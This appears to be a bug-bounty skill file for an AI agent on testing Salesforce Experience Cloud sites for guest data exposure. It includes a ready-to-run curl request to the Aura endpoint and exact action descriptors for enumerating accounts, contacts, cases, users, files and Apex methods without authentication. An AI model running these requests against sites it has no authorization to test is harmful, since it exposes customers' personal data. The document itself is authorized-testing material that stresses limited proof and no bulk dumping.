---
name: salesforce
description: Salesforce Experience Cloud / Communities — guest and low-privilege access to objects through the Aura and GraphQL endpoints, record enumeration, Apex controller exposure and file access
---

# Salesforce Experience Cloud (Communities)

Public Salesforce sites (`*.force.com`, `*.my.site.com`, `*.my.salesforce-sites.com`,
custom domains with `/s/` paths) expose the **Aura** framework to unauthenticated
guest users. Misconfigured sharing rules and object permissions let guests or
self-registered users read records — customers, cases, contacts, attachments.
This is one of the most consistently paid misconfiguration classes.

## Fingerprint

- Paths `/s/`, `/s/login/`, `/sfsites/aura`, `/aura`, `/s/sfsites/aura`; JS `/auraFW/javascript/<fwuid>/aura_prod.js`; cookies `renderCtx`, `pctrk`, `CookieConsentPolicy`.
- In page source: `"fwuid":"..."`, `"app":"siteforce:communityApp"`, loaded markup `"markup://siteforce:communityApp":"<id>"`.

## The Aura request

```bash
URL=https://target.my.site.com/s/sfsites/aura
CTX='{"mode":"PROD","fwuid":"<fwuid>","app":"siteforce:communityApp","loaded":{"APPLICATION@markup://siteforce:communityApp":"<id>"},"dn":[],"globals":{},"uad":false}'
MSG='{"actions":[{"id":"1;a","descriptor":"serviceComponent://ui.force.components.controllers.hostConfig.HostConfigController/ACTION$getConfigData","callingDescriptor":"UNKNOWN","params":{}}]}'
curl -s "$URL?r=1&ui-force-components-controllers-hostConfig.HostConfig.getConfigData=1" \
  --data-urlencode "message=$MSG" --data-urlencode "aura.context=$CTX" --data-urlencode "aura.token=undefined"
```

Get `fwuid` and the app markup id from the `/s/` page source. `aura.token=undefined`
= guest; for an authenticated test, take the token and cookies from your logged-in
browser session.

## Tests — probe and signal

| Action descriptor | Params | Vulnerable signal |
|---|---|---|
| `HostConfigController/ACTION$getConfigData` | `{}` | `apiNamesToKeyPrefixes` — list of all object names (standard + custom `__c`) visible to the session |
| `serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems` | `{"entityNameOrId":"Account","layoutType":"FULL","pageSize":100,"currentPage":0,"useTimeout":false,"getCount":true,"enableRowActions":false}` | records returned for the guest — data exposure. Iterate objects: `User`, `Contact`, `Account`, `Case`, `Lead`, `Opportunity`, `ContentDocument`, `Attachment`, `Order`, custom `__c` objects |
| `serviceComponent://ui.force.components.controllers.detail.DetailController/ACTION$getRecord` | `{"recordId":"<15/18-char id>","record":null,"inContextOfComponent":"","mode":"VIEW","layoutType":"FULL","defaultFieldValues":null,"navigationLocation":"LIST_VIEW_ROW"}` | full record by id (ids leak in pages, emails, URLs; prefixes from getConfigData) |
| `serviceComponent://ui.search.components.forcesearch.scopedresultsdatasource.ScopedResultsDataProviderController/ACTION$getLookupItems` | `{"scope":"User","term":"a","pageSize":10,...}` | user/employee search for guests |
| `aura://RecordUiController/ACTION$getObjectInfo` | `{"objectApiName":"Case"}` | field-level metadata |
| Custom Apex: `apex://<ClassName>/ACTION$<method>` (names from JS `c:` components and `"descriptor":"apex://` in loaded JS) | method params from the component | Apex methods without `with sharing` / CRUD checks returning data or performing writes |
| GraphQL: `/services/data/vXX.X/graphql` via Aura `GraphQLController` (newer orgs) | record queries | same exposure through a different endpoint |
| Files: `/sfc/servlet.shepherd/version/download/<068id>`, `/servlet/servlet.FileDownload?file=<00Pid>` | file content without auth | |
| Self-registration (`/s/login/SelfRegister`) | create a user, rerun all of the above | external user sees other customers' data |

Tooling: write a small script looping objects from `getConfigData` through
`getItems` and recording counts only. Open-source helpers (`aura-inspector`,
`sret`/"poc-salesforce-aura" style scripts) automate the same loop.

## Real-world patterns

`search_disclosed_reports(query="salesforce aura guest")`, `query="force.com"`.

## Proof standard

- The Aura request/response for a guest (or self-registered) session returning records of other users/customers. Show **counts and one redacted record**, not bulk data. Name the object and fields (PII? cases with attachments?).
- If an Apex method writes, demonstrate on a record you created.

## Anti-patterns

- Reporting `getConfigData` object lists alone.
- Objects intentionally public (knowledge articles, product catalog).
- Dumping all records; stop at proof.

## Tells from disclosed reports
- **Custom Apex controllers on Experience Cloud sites** allowed switching record ownership and reading attachments with medical records (DoD). Enumerate the aura actions and test record ids from another account.
